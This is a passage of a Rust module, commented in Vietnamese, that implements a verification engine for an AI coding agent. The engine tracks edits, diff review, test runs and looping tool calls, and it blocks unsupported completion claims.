//! Execution Verification Engine cho Rust host.
//!
//! Bản Rust bám `harness/verify.py`: agent vẫn do model điều khiển, nhưng lớp
//! này giữ bằng chứng thực tế của lượt chạy và chặn kết luận quá sớm:
//!
//!     understand → plan → execute → verify → critique → repair → complete
//!
//! Nó không thay model suy nghĩ; nó trả lời ba câu hỏi:
//!
//! - Đã sửa file nào, sau lần sửa cuối đã kiểm chứng lại chưa?
//! - Có tool call bị lặp y hệt, hoặc nhiều bước không tiến triển không?
//! - Kết quả test/diff có phải bằng chứng thật, hay chỉ là lời tuyên bố?
//!
//! Không dùng crate ngoài nên nhận diện lệnh và băm fingerprint được viết tay.

use std::collections::{BTreeMap, BTreeSet};
use std::env;
use std::fs;
use std::path::{Path, PathBuf};

use crate::json::{self, Json};
use crate::tools::ToolResult;

/// Cấu hình engine. Mặc định bật verify tự động.
#[derive(Debug, Clone)]
pub struct VerifyConfig {
    pub enabled: bool,
    pub auto_run_tests: bool,
    pub require_diff_review: bool,
    pub max_repair_rounds: usize,
    pub repeat_warn: usize,
    pub repeat_stop: usize,
    pub no_progress_warn: usize,
    pub no_progress_stop: usize,
    pub verify_timeout_ms: u64,
    /// Ghi đè lệnh kiểm chứng; `None` để tự nhận diện theo dấu hiệu dự án.
    pub verify_command: Option<String>,
}

impl Default for VerifyConfig {
    fn default() -> Self {
        Self {
            enabled: true,
            auto_run_tests: true,
            require_diff_review: true,
            max_repair_rounds: 2,
            repeat_warn: 3,
            repeat_stop: 5,
            no_progress_warn: 3,
            no_progress_stop: 5,
            verify_timeout_ms: 300_000,
            verify_command: None,
        }
    }
}

impl VerifyConfig {
    /// Đọc `[verify]` trong `config/harness.toml`, sau đó cho phép biến môi
    /// trường `HARNESS_VERIFY_*` ghi đè. Giữ `from_env` làm bí danh tương thích.
    pub fn load() -> Self {
        let defaults = Self::default();
        let table = crate::config::load_harness_table();
        let file_bool = |key: &str, fallback: bool| {
            crate::toml_lite::get_bool(&table, &format!("verify.{key}"), fallback)
        };
        let file_usize = |key: &str, fallback: usize| {
            crate::toml_lite::get_i64(&table, &format!("verify.{key}"), fallback as i64).max(0)
                as usize
        };
        let file_u64 = |key: &str, fallback: u64| {
            crate::toml_lite::get_i64(&table, &format!("verify.{key}"), fallback as i64).max(0)
                as u64
        };
        Self {
            enabled: env_bool("HARNESS_VERIFY")
                .unwrap_or_else(|| file_bool("enabled", defaults.enabled)),
            auto_run_tests: env_bool("HARNESS_VERIFY_AUTO_TESTS")
                .unwrap_or_else(|| file_bool("auto_run_tests", defaults.auto_run_tests)),
            require_diff_review: env_bool("HARNESS_VERIFY_DIFF")
                .unwrap_or_else(|| file_bool("require_diff_review", defaults.require_diff_review)),
            max_repair_rounds: env_usize("HARNESS_VERIFY_MAX_REPAIRS")
                .unwrap_or_else(|| file_usize("max_repair_rounds", defaults.max_repair_rounds)),
            repeat_warn: env_usize("HARNESS_VERIFY_REPEAT_WARN")
                .unwrap_or_else(|| file_usize("repeat_tool_warn", defaults.repeat_warn)),
            repeat_stop: env_usize("HARNESS_VERIFY_REPEAT_STOP")
                .unwrap_or_else(|| file_usize("repeat_tool_stop", defaults.repeat_stop)),
            no_progress_warn: env_usize("HARNESS_VERIFY_NO_PROGRESS_WARN")
                .unwrap_or_else(|| file_usize("no_progress_warn", defaults.no_progress_warn)),
            no_progress_stop: env_usize("HARNESS_VERIFY_NO_PROGRESS_STOP")
                .unwrap_or_else(|| file_usize("no_progress_stop", defaults.no_progress_stop)),
            verify_timeout_ms: env_u64("HARNESS_VERIFY_TIMEOUT_MS")
                .unwrap_or_else(|| file_u64("auto_test_timeout_ms", defaults.verify_timeout_ms)),
            verify_command: env::var("HARNESS_VERIFY_COMMAND")
                .ok()
                .map(|value| value.trim().to_string())
                .filter(|value| !value.is_empty())
                .or_else(|| {
                    let value = crate::toml_lite::get_str(&table, "verify.command", "");
                    if value.trim().is_empty() {
                        None
                    } else {
                        Some(value.trim().to_string())
                    }
                }),
        }
    }
}

fn env_bool(name: &str) -> Option<bool> {
    let value = env::var(name).ok()?;
    match value.trim().to_ascii_lowercase().as_str() {
        "1" | "true" | "yes" | "on" => Some(true),
        "0" | "false" | "no" | "off" => Some(false),
        _ => None,
    }
}

fn env_usize(name: &str) -> Option<usize> {
    env::var(name).ok()?.trim().parse().ok()
}

fn env_u64(name: &str) -> Option<u64> {
    env::var(name).ok()?.trim().parse().ok()
}

/// Một vấn đề phát hiện được. `severity = "block"` thì không được kết thúc.
#[derive(Debug, Clone, PartialEq, Eq)]
pub struct VerificationIssue {
    pub code: String,
    pub message: String,
    pub severity: String,
}

impl VerificationIssue {
    pub fn block(code: impl Into<String>, message: impl Into<String>) -> Self {
        Self {
            code: code.into(),
            message: message.into(),
            severity: "block".to_string(),
        }
    }

    pub fn warn(code: impl Into<String>, message: impl Into<String>) -> Self {
        Self {
            code: code.into(),
            message: message.into(),
            severity: "warn".to_string(),
        }
    }

    pub fn as_json(&self) -> Json {
        object(vec![
            ("code", Json::Str(self.code.clone())),
            ("message", Json::Str(self.message.clone())),
            ("severity", Json::Str(self.severity.clone())),
        ])
    }
}

/// Kết quả một lần chấm điểm kết luận.
#[derive(Debug, Clone)]
pub struct CompletionDecision {
    pub blocks: Vec<VerificationIssue>,
    pub warnings: Vec<VerificationIssue>,
    pub verified: Option<bool>,
    pub directive: String,
    pub evidence: Json,
}

impl Default for CompletionDecision {
    fn default() -> Self {
        Self {
            blocks: Vec::new(),
            warnings: Vec::new(),
            verified: None,
            directive: String::new(),
            evidence: Json::Null,
        }
    }
}

impl CompletionDecision {
    pub fn can_complete(&self) -> bool {
        self.blocks.is_empty()
    }

    pub fn as_event(&self) -> Json {
        object(vec![
            ("can_complete", Json::Bool(self.can_complete())),
            ("verified", option_bool(self.verified)),
            (
                "blocks",
                Json::Arr(self.blocks.iter().map(VerificationIssue::as_json).collect()),
            ),
            (
                "warnings",
                Json::Arr(
                    self.warnings
                        .iter()
                        .map(VerificationIssue::as_json)
                        .collect(),
                ),
            ),
            ("evidence", self.evidence.clone()),
        ])
    }
}

#[derive(Debug, Clone)]
struct VerifyRun {
    command: String,
    ok: bool,
    test: bool,
}

#[derive(Debug, Clone)]
struct AutoRun {
    command: String,
    step: usize,
    ok: bool,
    exit_code: Option<i32>,
    output: String,
}

/// Theo dõi tiến triển và bằng chứng kiểm chứng trong một lượt.
pub struct ExecutionVerifier {
    agent: String,
    enabled: bool,
    auto_run_tests: bool,
    require_diff_review: bool,
    max_repair_rounds: usize,
    repeat_warn: usize,
    repeat_stop: usize,
    no_progress_warn: usize,
    no_progress_stop: usize,
    verify_timeout_ms: u64,
    verify_command: Option<String>,
    is_git: bool,
    root: PathBuf,

    step: usize,
    seen: BTreeMap<String, (usize, u64)>,
    state_epoch: u64,
    step_progress: bool,
    no_progress: usize,
    changed: BTreeMap<String, usize>,
    reviewed: BTreeSet<String>,
    /// Hash nội dung file sau lần sửa gần nhất; dùng để phát hiện sửa rỗng.
    file_hashes: BTreeMap<String, u64>,
    /// File thực sự xuất hiện trong diff nội dung (không chỉ `--stat`).
    diff_covered: BTreeSet<String>,
    diff_seen: bool,
    edits_since_verify: usize,
    edit_epoch: u64,
    /// File cấu hình build/test vừa bị sửa trong lượt: không tự chạy lệnh
    /// verify vì lệnh có thể do chính agent viết.
    build_config_dirty: bool,
    auto_ran_epoch: Option<u64>,
    verify_runs: Vec<VerifyRun>,
    last_verify_step: usize,
    last_verify_ok: Option<bool>,
    last_verify_command: String,
    last_test_step: usize,
    last_test_ok: Option<bool>,
    last_test_command: String,
    regressions: BTreeSet<String>,
    repair_rounds: usize,
    directives: Vec<String>,
    stop_message: Option<String>,
    phase_name: String,
    todos: Vec<Json>,
    last_auto: Option<AutoRun>,
    events: Vec<(String, Json)>,
}

impl ExecutionVerifier {
    pub fn new(workdir: &Path, config: &VerifyConfig, agent: &str) -> Self {
        let repeat_warn = config.repeat_warn.max(2);
        let repeat_stop = config.repeat_stop.max(repeat_warn + 1);
        let no_progress_warn = config.no_progress_warn.max(2);
        let no_progress_stop = config.no_progress_stop.max(no_progress_warn + 1);
        let verify_command = config
            .verify_command
            .clone()
            .or_else(|| detect_verify_command(workdir));
        let mut verifier = Self {
            agent: if agent == "plan" { "plan" } else { "build" }.to_string(),
            enabled: config.enabled,
            auto_run_tests: config.auto_run_tests,
            require_diff_review: config.require_diff_review,
            max_repair_rounds: config.max_repair_rounds,
            repeat_warn,
            repeat_stop,
            no_progress_warn,
            no_progress_stop,
            verify_timeout_ms: config.verify_timeout_ms.max(1_000),
            verify_command,
            is_git: workdir.join(".git").exists(),
            root: workdir.to_path_buf(),
            step: 0,
            seen: BTreeMap::new(),
            state_epoch: 0,
            step_progress: false,
            no_progress: 0,
            changed: BTreeMap::new(),
            reviewed: BTreeSet::new(),
            file_hashes: BTreeMap::new(),
            diff_covered: BTreeSet::new(),
            diff_seen: false,
            edits_since_verify: 0,
            edit_epoch: 0,
            build_config_dirty: false,
            auto_ran_epoch: None,
            verify_runs: Vec::new(),
            last_verify_step: 0,
            last_verify_ok: None,
            last_verify_command: String::new(),
            last_test_step: 0,
            last_test_ok: None,
            last_test_command: String::new(),
            regressions: BTreeSet::new(),
            repair_rounds: 0,
            directives: Vec::new(),
            stop_message: None,
            phase_name: "understand".to_string(),
            todos: Vec::new(),
            last_auto: None,
            events: Vec::new(),
        };
        verifier.reset_turn();
        verifier
    }

    // -- vòng đời -------------------------------------------------------
    fn reset_turn(&mut self) {
        self.step = 0;
        self.seen.clear();
        self.state_epoch = 0;
        self.step_progress = false;
        self.no_progress = 0;
        self.changed.clear();
        self.reviewed.clear();
        self.file_hashes.clear();
        self.diff_covered.clear();
        self.diff_seen = false;
        self.edits_since_verify = 0;
        self.edit_epoch = 0;
        self.build_config_dirty = false;
        self.auto_ran_epoch = None;
        self.verify_runs.clear();
        self.last_verify_step = 0;
        self.last_verify_ok = None;
        self.last_verify_command.clear();
        self.last_test_step = 0;
        self.last_test_ok = None;
        self.last_test_command.clear();
        self.regressions.clear();
        self.repair_rounds = 0;
        self.directives.clear();
        self.stop_message = None;
        self.phase_name = "understand".to_string();
        self.todos.clear();
        self.last_auto = None;
        self.events.clear();
    }

    pub fn begin_turn(&mut self, _user_text: &str) {
        self.reset_turn();
    }

    /// Khôi phục trạng thái "còn thay đổi chưa kiểm chứng" từ event log của
    /// phiên trước. Nếu lượt trước kết thúc với `can_complete = false`, lượt
    /// này không được phép coi như sạch chỉ vì chưa có thay đổi mới.
    pub fn restore_from_events(&mut self, events: &[Json]) {
        if !self.enabled || self.agent == "plan" {
            return;
        }
        let Some(last) = events
            .iter()
            .rev()
            .find(|event| event.get("type").and_then(Json::as_str) == Some("verify.checked"))
        else {
            return;
        };
        let data = last.get("data").unwrap_or(&Json::Null);
        if data
            .get("can_complete")
            .and_then(Json::as_bool)
            .unwrap_or(true)
        {
            return;
        }
        let evidence = data.get("evidence").unwrap_or(&Json::Null);
        let mut seeded = 0usize;
        if let Some(files) = evidence.get("changed_files").and_then(Json::as_arr) {
            for file in files.iter().filter_map(Json::as_str) {
                let path = self.workspace_relative(file);
                if path.is_empty() {
                    continue;
                }
                self.changed.insert(path, 0);
                seeded += 1;
            }
        }
        if seeded == 0 {
            return;
        }
        self.reviewed.clear();
        self.diff_covered.clear();
        self.diff_seen = false;
        self.edits_since_verify = seeded;
        self.edit_epoch = self.edit_epoch.max(1);
        self.auto_ran_epoch = None;
        self.last_test_step = 0;
        self.last_test_ok = None;
        self.last_verify_step = 0;
        self.last_verify_ok = None;
        self.phase_name = "repair".to_string();
    }

    pub fn begin_step(&mut self, step: usize) {
        self.step = step;
        self.step_progress = false;
    }

    /// Đưa path từ tool call về dạng tương đối so với workspace. Model có thể
    /// gọi `write`/`read` bằng đường dẫn tuyệt đối; nếu giữ nguyên, cùng một
    /// file sẽ có hai khoá khác nhau (`/abs/app/Main.kt` và `app/Main.kt`)
    /// khiến bước "đọc lại file đã sửa" không bao giờ khớp.
    fn workspace_relative(&self, raw: &str) -> String {
        let mut path = raw.trim().replace('\\', "/");
        while let Some(rest) = path.strip_prefix("./") {
            path = rest.to_string();
        }
        if path.is_empty() {
            return path;
        }
        // `ToolRuntime` canonicalize workspace, còn model có thể gọi bằng path
        // tuyệt đối chưa canonical (`/data/data/...` ↔ `/data/user/0/...` trên
        // Android). So cả dạng gốc lẫn dạng canonical để cùng một file không
        // sinh hai khoá khác nhau.
        let mut roots = vec![self.root.to_string_lossy().replace('\\', "/")];
        if let Ok(root) = std::fs::canonicalize(&self.root) {
            let root = root.to_string_lossy().replace('\\', "/");
            if !roots.contains(&root) {
                roots.push(root);
            }
        }
        // Event cũ lưu path tuyệt đối đã bị cắt mất dấu `/` đầu
        // (`data/data/.../repo/app/Main.kt`). Thử thêm `/` để khôi phục đúng
        // đường dẫn tương đối thay vì giữ nguyên cả đường dẫn máy.
        let absolute = format!("/{path}");
        let mut candidates = vec![path.clone(), absolute.clone()];
        for candidate in [&path, &absolute] {
            if let Ok(resolved) = std::fs::canonicalize(candidate) {
                candidates.push(resolved.to_string_lossy().replace('\\', "/"));
            }
        }
        for root in &roots {
            let prefix = format!("{root}/");
            for candidate in &candidates {
                if let Some(rest) = candidate.strip_prefix(&prefix) {
                    if !rest.is_empty() {
                        return rest.to_string();
                    }
                }
            }
        }
        path.trim_start_matches('/').to_string()
    }

    #[allow(dead_code)] // dùng trong test và để caller đọc trạng thái pha
    pub fn phase(&self) -> &str {
        &self.phase_name
    }

    pub fn verify_timeout_ms(&self) -> u64 {
        self.verify_timeout_ms
    }

    /// Drain event telemetry (`verify.phase`, ...) cho caller ghi vào session.
    pub fn take_events(&mut self) -> Vec<(String, Json)> {
        std::mem::take(&mut self.events)
    }

    fn set_phase(&mut self, name: &str) {
        if name == self.phase_name {
            return;
        }
        self.phase_name = name.to_string();
        self.events.push((
            "verify.phase".to_string(),
            object(vec![
                ("phase", Json::Str(name.to_string())),
                ("step", Json::Num(self.step as f64)),
            ]),
        ));
    }

    // -- quan sát tool --------------------------------------------------
    pub fn observe_tool(
        &mut self,
        name: &str,
        args: &Json,
        result: &ToolResult,
    ) -> Vec<VerificationIssue> {
        if !self.enabled {
            return Vec::new();
        }
        let mut issues = Vec::new();
        let fingerprint = tool_fingerprint(name, args);
        let previous = self.seen.get(&fingerprint).copied();
        let count = match previous {
            Some((_previous_count, epoch))
                if name != "write" && name != "edit" && epoch != self.state_epoch =>
            {
                // Sau khi file/test thay đổi, đọc lại cùng file là việc hợp lý.
                1
            }
            Some((previous_count, _)) => previous_count + 1,
            None => 1,
        };
        self.seen.insert(fingerprint, (count, self.state_epoch));
        let failed = failed(result);
        let ok = !failed;
        let new_call = count == 1;
        let mut progress = false;

        if (name == "write" || name == "edit") && ok {
            let path = self.workspace_relative(&path_of(args));
            if !path.is_empty() {
                let fingerprint = file_fingerprint(&self.root, &path).or_else(|| {
                    args.get("content")
                        .or_else(|| args.get("new"))
                        .and_then(Json::as_str)
                        .map(|text| fnv1a64(text.as_bytes()))
                });
                let unchanged = fingerprint
                    .map(|hash| self.file_hashes.get(&path).copied() == Some(hash))
                    .unwrap_or(false);
                if unchanged {
                    // Ghi lại đúng nội dung cũ: không phải tiến triển, cũng không
                    // làm mất trạng thái đã đọc diff của lần sửa trước.
                    issues.push(VerificationIssue::warn(
                        "no_effective_change",
                        format!("`{path}` được ghi lại nhưng nội dung không đổi."),
                    ));
                } else {
                    if let Some(hash) = fingerprint {
                        self.file_hashes.insert(path.clone(), hash);
                    }
                    self.changed.insert(path.clone(), self.step);
                    if is_build_config_path(&path) {
                        self.build_config_dirty = true;
                    }
                    self.reviewed.remove(&path);
                    self.diff_covered.remove(&path);
                    self.diff_seen = false;
                    self.edits_since_verify += 1;
                    self.edit_epoch += 1;
                    self.state_epoch += 1;
                    progress = true;
                    self.set_phase("execute");
                }
            }
        } else if name == "read" && ok {
            let path = self.workspace_relative(&path_of(args));
            // `read` file rỗng hoặc offset vượt EOF trả về câu thông báo thay
            // cho nội dung. Nếu tính câu đó là bằng chứng thì model có thể
            // "review" bằng `read` với offset bất kỳ mà không đọc gì.
            let empty_notice = result.output.trim() == "(file rỗng hoặc offset vượt số dòng)";
            let has_content = !empty_notice && !result.output.trim().is_empty();
            if has_content && self.changed.contains_key(&path) && self.step >= self.changed[&path] {
                self.reviewed.insert(path);
            }
            progress = new_call;
        } else if name == "bash" {
            let command = args
                .get("command")
                .and_then(Json::as_str)
                .unwrap_or("")
                .to_string();
            let edits_before = self.edits_since_verify;
            // Kể cả khi repo không có lệnh test nhận diện được (verify_command
            // = None), CI/`node --check` vẫn là bằng chứng kiểm chứng thật;
            // nếu bỏ qua ở đây thì mọi lần xong việc đều bị coi là chưa verified.
            if is_verify_command(&command) {
                issues.extend(self.record_verify(&command, result, self.step));
                progress = ok && (new_call || edits_before > 0);
                self.set_phase("verify");
            } else if let Some(kind) = diff_command_kind(&command) {
                if ok {
                    match kind {
                        DiffKind::Content => {
                            let paths = parse_diff_paths(&result.output);
                            if !paths.is_empty() {
                                self.diff_covered.extend(paths);
                                self.diff_seen = true;
                                progress = true;
                            }
                            // Output rỗng hoặc không có header file: không đủ bằng
                            // chứng đã đọc nội dung; model phải `read` lại file.
                        }
                        DiffKind::Names => {
                            // `--name-only`/`--stat` cho biết file nhưng không cho
                            // đọc nội dung; không tính là đã review diff.
                            progress = ok && new_call;
                        }
                    }
                }
                self.set_phase("verify");
            } else {
                progress = ok && new_call;
                if progress {
                    self.set_phase("execute");
                }
            }
        } else if name == "todo" && ok {
            let items = args
                .get("items")
                .and_then(Json::as_arr)
                .map(|values| values.to_vec())
                .unwrap_or_default();
            if items != self.todos {
                self.todos = items;
                progress = true;
                self.set_phase("plan");
            }
        } else if name == "question" {
            progress = ok;
        } else {
            progress = ok && new_call;
        }

        if progress {
            self.step_progress = true;
        }

        if count >= self.repeat_stop {
            self.stop_message = Some(format!(
                "tool `{name}` bị gọi lặp y hệt {count} lần; dừng để tránh vòng lặp."
            ));
            issues.push(VerificationIssue::block(
                "repeat_tool_stop",
                format!("Tool `{name}` lặp y hệt {count} lần. Cần đổi cách làm thay vì thử lại."),
            ));
        } else if count == self.repeat_warn {
            issues.push(VerificationIssue::warn(
                "repeat_tool",
                format!("Tool `{name}` đã lặp y hệt {count} lần; nên kiểm tra lại giả định."),
            ));
            self.directives.push(format!(
                "[Harness Verify] Tool `{name}` đã được gọi lặp y hệt {count} lần. \
                 Đừng thử lại y nguyên: đọc kỹ kết quả, đổi cách tiếp cận hoặc hỏi người dùng."
            ));
            self.set_phase("critique");
        }

        issues
    }

    pub fn end_step(&mut self) -> Vec<VerificationIssue> {
        if !self.enabled {
            return Vec::new();
        }
        let mut issues = Vec::new();
        if self.step_progress {
            self.no_progress = 0;
            return issues;
        }
        self.no_progress += 1;
        if self.no_progress >= self.no_progress_stop {
            self.stop_message = Some(format!(
                "không có tiến triển sau {} bước liên tiếp; dừng để tránh lãng phí.",
                self.no_progress
            ));
            issues.push(VerificationIssue::block(
                "no_progress_stop",
                format!(
                    "Không có tiến triển sau {} bước liên tiếp.",
                    self.no_progress
                ),
            ));
        } else if self.no_progress == self.no_progress_warn {
            issues.push(VerificationIssue::warn(
                "no_progress",
                format!(
                    "{} bước liên tiếp không tạo ra thay đổi hay kết quả mới.",
                    self.no_progress
                ),
            ));
            self.directives.push(format!(
                "[Harness Verify] {} bước liên tiếp không có tiến triển \
                 (không sửa file, không có kết quả kiểm chứng mới). Hãy dừng đọc lặp, \
                 tóm tắt đang tắc ở đâu và chọn bước tiếp theo có kết quả kiểm chứng được.",
                self.no_progress
            ));
            self.set_phase("critique");
        }
        issues
    }

    pub fn take_directive(&mut self) -> String {
        if self.directives.is_empty() {
            return String::new();
        }
        let text = self.directives.join("\n\n");
        self.directives.clear();
        text
    }

    pub fn take_stop(&mut self) -> Option<String> {
        self.stop_message.take()
    }

    // -- kiểm chứng -----------------------------------------------------
    pub fn verify_command(&self) -> Option<&str> {
        self.verify_command.as_deref()
    }

    /// Ghi nhận thay đổi filesystem phát hiện ngoài tool `write`/`edit`
    /// (thường là `bash` với `sed -i`, `git apply`, formatter, hoặc subagent).
    /// Nếu bỏ qua bước này, verify engine tưởng lượt không đổi gì và cho qua.
    pub fn observe_fs_changes(&mut self, paths: &[String]) -> Vec<VerificationIssue> {
        if !self.enabled || paths.is_empty() {
            return Vec::new();
        }
        let mut issues = Vec::new();
        for raw in paths {
            let path = self.workspace_relative(raw);
            if path.is_empty() || path == ".git" || path.starts_with(".git/") {
                continue;
            }
            // File bị xoá cũng là thay đổi; dùng hash cảm biến riêng.
            let hash = file_fingerprint(&self.root, &path).unwrap_or(0);
            if self.file_hashes.get(&path).copied() == Some(hash) {
                continue;
            }
            self.file_hashes.insert(path.clone(), hash);
            self.changed.insert(path.clone(), self.step);
            if is_build_config_path(&path) {
                self.build_config_dirty = true;
                issues.push(VerificationIssue::warn(
                    "build_config_changed",
                    format!(
                        "`{path}` là cấu hình build/test và vừa bị sửa; \
                         không tự chạy lệnh verify cho tới khi người dùng xác nhận."
                    ),
                ));
            }
            self.reviewed.remove(&path);
            self.diff_covered.remove(&path);
            self.diff_seen = false;
            self.edits_since_verify += 1;
            self.edit_epoch += 1;
            self.state_epoch += 1;
            self.step_progress = true;
            self.set_phase("execute");
        }
        issues
    }

    pub fn should_auto_verify(&self) -> bool {
        self.enabled
            && self.auto_run_tests
            && self.agent == "build"
            && !self.build_config_dirty
            && !self.changed.is_empty()
            && self.edits_since_verify > 0
            && self.verify_command.is_some()
            && self.auto_ran_epoch != Some(self.edit_epoch)
    }

    pub fn record_external_verify(
        &mut self,
        command: &str,
        result: &ToolResult,
    ) -> Vec<VerificationIssue> {
        let issues = self.record_verify(command, result, self.step);
        self.auto_ran_epoch = Some(self.edit_epoch);
        let failed = failed(result);
        self.last_auto = Some(AutoRun {
            command: command.to_string(),
            step: self.step,
            ok: !failed,
            exit_code: result.exit_code,
            output: clip(&result.output, 1_200),
        });
        issues
    }

    fn record_verify(
        &mut self,
        command: &str,
        result: &ToolResult,
        step: usize,
    ) -> Vec<VerificationIssue> {
        let mut issues = Vec::new();
        let failed = failed(result);
        let is_test = is_test_command(command);
        let previous_ok = self
            .verify_runs
            .iter()
            .any(|run| run.command == command && run.ok && run.test);
        self.verify_runs.push(VerifyRun {
            command: command.to_string(),
            ok: !failed,
            test: is_test,
        });
        self.last_verify_command = command.to_string();
        self.last_verify_step = step;
        self.last_verify_ok = Some(!failed);
        if is_test || self.verify_command.is_none() {
            self.edits_since_verify = 0;
        }
        if is_test {
            self.last_test_command = command.to_string();
            self.last_test_step = step;
            self.last_test_ok = Some(!failed);
        }
        if failed && is_test && previous_ok {
            self.regressions.insert(command.to_string());
            issues.push(VerificationIssue::block(
                "regression",
                format!("`{command}` từng pass nhưng giờ fail: thay đổi mới có thể tạo lỗi mới."),
            ));
            self.directives.push(format!(
                "[Harness Verify] `{command}` từng pass trước đó nhưng giờ fail. \
                 Đây là regression: đọc lỗi, sửa nguyên nhân rồi chạy lại test."
            ));
        } else if !failed {
            self.regressions.remove(command);
            self.state_epoch += 1;
        }
        issues
    }

    fn diff_required(&self) -> bool {
        self.require_diff_review && (self.is_git || self.verify_command.is_some())
    }

    pub fn diff_reviewed(&self) -> bool {
        if !self.diff_required() {
            return true;
        }
        if self.changed.is_empty() {
            return true;
        }
        if self.diff_seen
            && self
                .changed
                .keys()
                .all(|path| self.diff_covered.contains(path))
        {
            return true;
        }
        // Đọc lại từng file đã sửa cũng là bằng chứng hợp lệ, nhưng chỉ tính
        // file có nội dung thực sự được đọc (read rỗng không tính).
        self.changed
            .keys()
            .all(|path| self.reviewed.contains(path) || self.diff_covered.contains(path))
    }

    pub fn verified_evidence(&self) -> Option<bool> {
        if self.changed.is_empty() {
            return None;
        }
        let last_edit = self.changed.values().copied().max().unwrap_or(0);
        if self.verify_command.is_none() {
            // Không có bộ test nhận diện được: build/lint/compile sau lần sửa
            // cuối vẫn là bằng chứng, nhưng không được coi là test pass.
            let build_ok = self.last_verify_ok == Some(true) && self.last_verify_step >= last_edit;
            return Some(build_ok && self.diff_reviewed());
        }
        let tests_ok = self.last_test_ok == Some(true) && self.last_test_step >= last_edit;
        Some(tests_ok && self.diff_reviewed())
    }

    // -- kết luận -------------------------------------------------------
    pub fn register_repair(&mut self) -> bool {
        if self.repair_rounds >= self.max_repair_rounds {
            return false;
        }
        self.repair_rounds += 1;
        true
    }

    pub fn evidence(&self) -> Json {
        object(vec![
            (
                "changed_files",
                Json::Arr(
                    self.changed
                        .keys()
                        .map(|path| Json::Str(path.clone()))
                        .collect(),
                ),
            ),
            ("diff_reviewed", Json::Bool(self.diff_reviewed())),
            (
                "diff_covered",
                Json::Arr(
                    self.diff_covered
                        .iter()
                        .map(|path| Json::Str(path.clone()))
                        .collect(),
                ),
            ),
            ("verify_command", option_str(&self.verify_command)),
            (
                "last_verify_command",
                Json::Str(self.last_verify_command.clone()),
            ),
            ("last_verify_ok", option_bool(self.last_verify_ok)),
            ("last_verify_step", Json::Num(self.last_verify_step as f64)),
            (
                "last_test_command",
                Json::Str(self.last_test_command.clone()),
            ),
            ("last_test_ok", option_bool(self.last_test_ok)),
            ("last_test_step", Json::Num(self.last_test_step as f64)),
            (
                "edits_since_verify",
                Json::Num(self.edits_since_verify as f64),
            ),
            (
                "regressions",
                Json::Arr(
                    self.regressions
                        .iter()
                        .map(|command| Json::Str(command.clone()))
                        .collect(),
                ),
            ),
            ("repair_rounds", Json::Num(self.repair_rounds as f64)),
            ("no_progress_streak", Json::Num(self.no_progress as f64)),
            ("phase", Json::Str(self.phase_name.clone())),
            (
                "last_auto",
                match &self.last_auto {
                    Some(run) => object(vec![
                        ("command", Json::Str(run.command.clone())),
                        ("step", Json::Num(run.step as f64)),
                        ("ok", Json::Bool(run.ok)),
                        (
                            "exit_code",
                            run.exit_code
                                .map(|code| Json::Num(code as f64))
                                .unwrap_or(Json::Null),
                        ),
                        ("output", Json::Str(run.output.clone())),
                    ]),
                    None => Json::Null,
                },
            ),
        ])
    }

    pub fn finalize(&mut self, answer: &str, step: usize) -> CompletionDecision {
        if step > 0 {
            self.step = step;
        }
        let evidence = self.evidence();
        if !self.enabled || self.agent == "plan" {
            self.set_phase("complete");
            return CompletionDecision {
                verified: None,
                evidence,
                ..CompletionDecision::default()
            };
        }

        self.set_phase("critique");
        let mut blocks = Vec::new();
        let mut warnings = Vec::new();

        if !self.changed.is_empty() {
            if !self.diff_reviewed() {
                blocks.push(VerificationIssue::block(
                    "diff_unreviewed",
                    "Chưa đọc lại diff/file đã sửa sau thay đổi cuối.",
                ));
            }
            if let Some(verify_command) = self.verify_command.clone() {
                let last_edit = self.changed.values().copied().max().unwrap_or(0);
                if self.last_test_ok.is_none() || self.last_test_step < last_edit {
                    blocks.push(VerificationIssue::block(
                        "tests_not_run",
                        format!("Chưa chạy lại test `{verify_command}` sau lần sửa cuối."),
                    ));
                } else if self.last_test_ok == Some(false) {
                    let command = if self.last_test_command.is_empty() {
                        verify_command
                    } else {
                        self.last_test_command.clone()
                    };
                    blocks.push(VerificationIssue::block(
                        "tests_failed",
                        format!("`{command}` đang fail; chưa có bằng chứng sửa xong."),
                    ));
                }
            } else {
                warnings.push(VerificationIssue::warn(
                    "no_test_command",
                    "Không tìm thấy bộ test/build phù hợp để tự kiểm chứng.",
                ));
            }
            if !self.regressions.is_empty() {
                blocks.push(VerificationIssue::block(
                    "regression",
                    "Có test từng pass rồi fail lại: ".to_string()
                        + &self
                            .regressions
                            .iter()
                            .cloned()
                            .collect::<Vec<_>>()
                            .join(", "),
                ));
            }
        }

        let mut verified = self.verified_evidence();
        if !blocks.is_empty() {
            // Còn vấn đề chặn thì chưa thể coi là đã kiểm chứng, kể cả khi một
            // lệnh test khác vừa pass (regression của lệnh cũ vẫn còn).
            verified = Some(false);
        }
        if !self.changed.is_empty() && verified != Some(true) && claims_success(answer) {
            // Không cho kết thúc "succeeded" khi có file thay đổi nhưng chưa có
            // bằng chứng kiểm chứng (test/build/CI sau lần sửa cuối). Đây là lỗi
            // từng xảy ra: model tuyên bố "complete and verified" dù chỉ đọc
            // diff và chạy `gh run list`, không có kết quả kiểm chứng nào.
            blocks.push(VerificationIssue::block(
                "success_without_evidence",
                "Câu trả lời tuyên bố hoàn thành nhưng chưa có bằng chứng kiểm chứng (test/build/CI sau lần sửa cuối).",
            ));
        }

        let directive = if blocks.is_empty() {
            self.set_phase("complete");
            String::new()
        } else {
            self.set_phase("repair");
            self.repair_directive(&blocks, &warnings)
        };

        CompletionDecision {
            blocks,
            warnings,
            verified,
            directive,
            evidence: self.evidence(),
        }
    }

    fn repair_directive(
        &self,
        blocks: &[VerificationIssue],
        warnings: &[VerificationIssue],
    ) -> String {
        let mut lines =
            vec!["[Harness Verify] Chưa thể kết thúc vì thiếu bằng chứng kiểm chứng:".to_string()];
        lines.extend(blocks.iter().map(|issue| format!("- {}", issue.message)));
        lines.push("Hãy làm ngay, bằng tool thật:".to_string());
        let mut index = 1;
        if blocks.iter().any(|issue| issue.code == "diff_unreviewed") {
            if self.is_git {
                lines.push(format!(
                    "{index}. Chạy `git diff` và đọc nội dung thay đổi (đừng dùng \
                     `--stat`/`--check` thay cho diff). File mới chưa được git theo dõi \
                     sẽ không hiện trong `git diff`: `read` lại từng file đó, hoặc chạy \
                     `git add -N <file>` rồi `git diff`."
                ));
            } else {
                lines.push(format!(
                    "{index}. Đọc lại từng file đã sửa (dùng `read`) để rà thay đổi."
                ));
            }
            index += 1;
        }
        if let Some(command) = &self.verify_command {
            lines.push(format!("{index}. Chạy `{command}`, đọc kỹ kết quả."));
            index += 1;
        }
        if blocks
            .iter()
